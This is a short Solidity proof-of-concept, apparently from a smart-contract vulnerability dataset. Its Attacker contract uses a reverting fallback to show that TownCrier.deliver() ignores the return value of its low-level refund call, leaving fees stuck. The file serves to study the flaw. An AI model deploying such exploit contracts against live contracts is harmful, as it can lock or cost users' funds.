pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0x89c1b3807d4c67df034fffb62f3509561218d30b.sol";

// Proof-of-concept for the unchecked low-level call in TownCrier.deliver().
// The error-refund branch does:
//     requests[requestId].requester.call.gas(2300).value(fee)();
// without checking the return value. If the refund silently fails, the
// request is still marked DELIVERED and the fee stays stuck in TownCrier,
// so the requester (victim) loses their funds. A correct fix checks the
// return value and reverts, which this contract forces to happen.
contract Attacker {
    TownCrier public tc;
    bool public rejecting = true;

    constructor(address _tc) public {
        tc = TownCrier(_tc);
    }

    // Forward the whole value into a normal (sufficiently-funded) request.
    function makeRequest(uint8 requestType, bytes32[] requestData) public payable returns (int) {
        return tc.request.value(msg.value)(requestType, address(0), bytes4(0), 0, requestData);
    }

    function stopRejecting() public {
        rejecting = false;
    }

    // Reject incoming ether so the unchecked refund call fails silently.
    function () public payable {
        if (rejecting) {
            revert();
        }
    }
}
